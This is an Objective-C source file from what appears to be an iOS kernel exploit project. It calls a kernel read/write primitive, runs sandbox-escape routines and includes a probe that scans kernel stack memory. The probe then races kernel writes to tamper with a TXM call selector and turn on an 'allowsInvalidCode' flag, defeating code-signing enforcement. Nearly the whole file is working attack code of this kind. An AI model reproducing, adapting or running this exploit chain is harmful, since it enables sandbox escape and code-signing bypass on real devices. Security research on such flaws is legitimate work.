#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern kern_return_t vm_protect(vm_map_t target_task, vm_address_t address, vm_size_t size, boolean_t set_maximum, vm_prot_t new_protection);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gEVA = 0;
static volatile uint64_t gECycles = 0;

static void* P1iWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    void* pAnon = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    void* pFile = MAP_FAILED;
    int fd = -1;
    NSString* exePath = [[NSBundle mainBundle] executablePath];
    if (exePath) fd = open(exePath.UTF8String, O_RDONLY);
    if (fd >= 0) pFile = mmap(NULL, 0x10000, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, (off_t)0x20000);
    gEVA = (uint64_t)pAnon;
    TXMP1_LOG(@"worker maps anon=%p file=%p", pAnon, pFile);
    gEStage = 1;
    uint64_t cyc = 0;
    while (!gEStop) {
        if (gEStage == 10 || gEStage == 1) {
            if (pFile != MAP_FAILED) {
                void* fp = (void*)((uint64_t)pFile + 0x8000);
                mprotect(fp, 0x4000, PROT_READ);
                mprotect(fp, 0x4000, PROT_READ | PROT_EXEC);
                mprotect(fp, 0x4000, PROT_READ | PROT_WRITE);
            }
            if (pAnon != MAP_FAILED) {
                mprotect(pAnon, 0x4000, PROT_READ | PROT_EXEC);
                vm_protect(mach_task_self(), (vm_address_t)pAnon, 0x4000, 0, PROT_READ | PROT_WRITE);
                mprotect(pAnon, 0x4000, PROT_READ | PROT_WRITE);
            }
            // Also call vm_protect with MAP_JIT-style max prot / set_maximum=1 on anon page (non-destructive)
            if (pAnon != MAP_FAILED) {
                vm_protect(mach_task_self(), (vm_address_t)pAnon, 0x4000, 1, PROT_READ | PROT_EXEC);
                vm_protect(mach_task_self(), (vm_address_t)pAnon, 0x4000, 1, PROT_READ | PROT_WRITE);
                mprotect(pAnon, 0x4000, PROT_READ | PROT_WRITE);
            }
            cyc++;
            if ((cyc & 0xf) == 0) gECycles = cyc;
        } else {
            usleep(1000);
        }
    }
    gECycles = cyc;
    if (pFile != MAP_FAILED) munmap(pFile, 0x10000);
    if (fd >= 0) close(fd);
    if (pAnon != MAP_FAILED) munmap(pAnon, 0x4000);
    return NULL;
}

// Diagnostics on one 16KB stack buffer; returns best safe pAddr with caller_sp[0]==txmAS (or canonical match).
static uint64_t P1iAnalyzeStack(uint64_t ksBase, uint64_t txmAS, int snapIdx, int doLog) {
    uint8_t* buf = (uint8_t*)malloc(0x4000);
    memset(buf, 0, 0x4000);
    if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) { free(buf); return 0; }

    int selNaHits = 0;
    uint64_t best = 0;
    uint32_t bestOff = 0;
    int shown = 0;

    // 1. All slots where selector in 1..56 and na in 0..7 (regardless of flag bytes!)
    for (uint32_t o = 0x40; o + 0x20 <= 0x4000; o += 4) {
        uint32_t s = *(uint32_t*)(buf + o);
        uint32_t na = *(uint32_t*)(buf + o + 0xc);
        if (s < 1 || s > 56 || na > 7) continue;
        selNaHits++;
        uint64_t q0 = *(uint64_t*)(buf + o);
        uint8_t b4 = (uint8_t)(q0 >> 32), b5 = (uint8_t)(q0 >> 40), b6 = (uint8_t)(q0 >> 48), b7 = (uint8_t)(q0 >> 56);
        if (doLog && shown < 30) {
            shown++;
            uint64_t qm20 = *(uint64_t*)(buf + o - 0x20);
            uint64_t qm10 = *(uint64_t*)(buf + o - 0x10);
            uint64_t qm18 = *(uint64_t*)(buf + o - 0x18);
            uint32_t nout = *(uint32_t*)(buf + o + 0x10);
            TXMP1_LOG(@"s%d rawSel off=%#x sel=%u na=%u b4..7=%u,%u,%u,%u nout=%u [p-0x20]=%#llx [p-0x10]=%#llx [p-0x18]=%#llx",
                      snapIdx, o, s, na, b4, b5, b6, b7, nout,
                      (unsigned long long)qm20, (unsigned long long)qm10, (unsigned long long)qm18);
        }
        // Safe selector-41 race candidate: failure_fatal (b6 bit0) == 0, nout in 0..1, caller_sp[0]==txmAS at some d in 0x10..0x60 step 8
        if ((b6 & 1) == 0 && nout <= 1 && s != 0x29) {
            uint64_t foundArg0 = 0;
            uint32_t foundD = 0;
            for (uint32_t d = 0x10; d <= 0x60; d += 8) {
                if (o < d) continue;
                uint64_t v = *(uint64_t*)(buf + o - d);
                if (v == txmAS || RCDemoPointerForAccess(v) == txmAS) {
                    // d must be 16-aligned for caller_sp alignment (caller_sp = wrapper_sp 16-aligned, p 16-aligned? p may be 8-aligned -> d mult of 8; keep all)
                    foundArg0 = v;
                    foundD = d;
                    break;
                }
            }
            if (foundArg0 && foundD) {
                // Verify exact canonical pointer equality (if tag-stripped differs, skip for strict safety)
                if (foundArg0 == txmAS) {
                    best = ksBase + o;
                    bestOff = o;
                }
            }
        }
    }

    // 2. Adjacent (pPtr, csPtr) pair scan — txm_kernel_call's stp x0, x8, [sp_new, #0x38] signature.
    int pairHits = 0;
    if (doLog) {
        int pShown = 0;
        for (uint32_t so = 0; so + 0x10 <= 0x4000; so += 8) {
            uint64_t pPtr = *(uint64_t*)(buf + so);
            uint64_t csPtr = *(uint64_t*)(buf + so + 8);
            if (pPtr < ksBase || pPtr >= ksBase + 0x4000 || csPtr < ksBase || csPtr >= ksBase + 0x4000) continue;
            if (pPtr <= csPtr || (pPtr & 7) || (csPtr & 0xf)) continue;
            uint64_t diff = pPtr - csPtr;
            if (diff < 0x10 || diff > 0x60 || (diff & 0xf)) continue;
            pairHits++;
            uint32_t pOff = (uint32_t)(pPtr - ksBase);
            uint32_t csOff = (uint32_t)(csPtr - ksBase);
            if (pOff + 0x18 > 0x4000 || csOff + 0x28 > 0x4000) continue;
            uint32_t s = *(uint32_t*)(buf + pOff);
            uint32_t na = *(uint32_t*)(buf + pOff + 0xc);
            uint64_t c0 = *(uint64_t*)(buf + csOff);
            if (pShown++ < 25) {
                TXMP1_LOG(@"s%d pair at stOff=%#x: p=%#llx(off=%#x sel=%u na=%u) cs=%#llx(off=%#x d=%#llx) cs[0]=%#llx cs[1]=%#llx cs[2]=%#llx (txmAS=%#llx)",
                          snapIdx, so, (unsigned long long)pPtr, pOff, s, na,
                          (unsigned long long)csPtr, csOff, (unsigned long long)diff,
                          (unsigned long long)c0, (unsigned long long)*(uint64_t*)(buf+csOff+8), (unsigned long long)*(uint64_t*)(buf+csOff+16),
                          (unsigned long long)txmAS);
            }
        }
    }
    TXMP1_LOG(@"s%d summary selNaHits=%d pairHits=%d best=%#llx (txmAS=%#llx)", snapIdx, selNaHits, pairHits, (unsigned long long)best, (unsigned long long)txmAS);
    free(buf);
    (void)bestOff;
    return best;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1i (raw txm_call_t + pair dump + failure_fatal-safe selector-41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly (no panic): %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      uint64_t slide = info.kernelSlide;
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", slide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap);

      gEStage = 0; gEStop = 0; gEPort = 0; gEVA = 0; gECycles = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1iWorker, NULL);
      for (int i = 0; i < 3000 && gEStage != 1; i++) usleep(1000);
      __sync_synchronize();
      gEStage = 10;
      for (int i = 0; i < 3000 && gECycles < 100; i++) usleep(1000);

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ksBase=%#llx", (unsigned long long)wThreadPort, (unsigned long long)ksBase);

      uint64_t candList[64]; int nCands = 0;
      for (int s = 0; s < 4 && ksBase; s++) {
          uint64_t b = P1iAnalyzeStack(ksBase, txmAS, s, s < 2);
          if (b) {
              BOOL dup = NO;
              for (int k = 0; k < nCands; k++) if (candList[k] == b) dup = YES;
              if (!dup && nCands < 64) candList[nCands++] = b;
          }
          usleep(20000);
      }
      TXMP1_LOG(@"found %d distinct arg0==txmAS candidates across snapshots", nCands);

      // Pick candidate that still verifies live: arg0==txmAS, failure_fatal byte b6 bit0==0, na<=7, nout<=1, sel in 1..56.
      uint64_t pAddr = 0, origP0 = 0;
      for (int k = 0; k < nCands; k++) {
          uint64_t p = candList[k];
          uint64_t q0 = TXMP1Read64(p);
          uint32_t sel = (uint32_t)(q0 & 0xffffffffULL);
          uint8_t b6 = (uint8_t)(q0 >> 48);
          uint32_t na = 0, nout = 0;
          TXMP1Read(p + 0xc, &na, 4);
          TXMP1Read(p + 0x10, &nout, 4);
          TXMP1_LOG(@"verify cand p=%#llx liveQ0=%#llx sel=%u b6=%u na=%u nout=%u", (unsigned long long)p, q0, sel, b6, na, nout);
          if (!pAddr && sel >= 1 && sel <= 56 && sel != 0x29 && (b6 & 1) == 0 && na <= 7 && nout <= 1) {
              pAddr = p; origP0 = q0;
          }
      }
      TXMP1_LOG(@"selected pAddr=%#llx origP0=%#llx type24=%u allow0=%u", (unsigned long long)pAddr, origP0, asType24, allow0);

      BOOL hit = NO;
      uint64_t wOK = 0, wTry = 0;
      uint8_t allowAfter = allow0;
      if (pAddr && asType24 != 1 && ((origP0 >> 48) & 1) == 0) {
          uint64_t modVal = (origP0 & 0xffffffff00000000ULL) | 0x29ULL;
          struct timespec tsStart, tsNow, tsLog;
          clock_gettime(CLOCK_MONOTONIC, &tsStart);
          tsLog = tsStart;
          while (1) {
              for (int i = 0; i < 128; i++) {
                  wTry++;
                  if (krw_kwrite64_exact_noreadback(pAddr, modVal) == KRWStatusOK) wOK++;
              }
              uint8_t ab = 0;
              if (krw_kreadbuf(txmAS + 0x30, &ab, 1) == KRWStatusOK) {
                  if (ab & 1) {
                      hit = YES; allowAfter = ab;
                      TXMP1_LOG(@"RACE HIT DETECTED! allowsInvalidCode=%u after wOK=%llu wTry=%llu cyc=%llu",
                                ab, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)gECycles);
                      break;
                  }
              }
              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 1.0) {
                  uint64_t liveP = TXMP1Read64(pAddr);
                  tsLog = tsNow;
                  TXMP1_LOG(@"race t=%.2fs wOK=%llu wTry=%llu liveP=%#llx allowByte=%u cyc=%llu",
                            elapsed, (unsigned long long)wOK, (unsigned long long)wTry, (unsigned long long)liveP, ab, (unsigned long long)gECycles);
              }
              if (elapsed >= 10.0) {
                  TXMP1_LOG(@"race ended 10s wOK=%llu wTry=%llu allowByte=%u", (unsigned long long)wOK, (unsigned long long)wTry, ab);
                  break;
              }
          }
      }

      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);
      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      TXMP1_LOG(@"POST race: cycles=%llu wOK=%llu allowByte=%u hit=%d", (unsigned long long)gECycles, (unsigned long long)wOK, allowAfter, hit);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
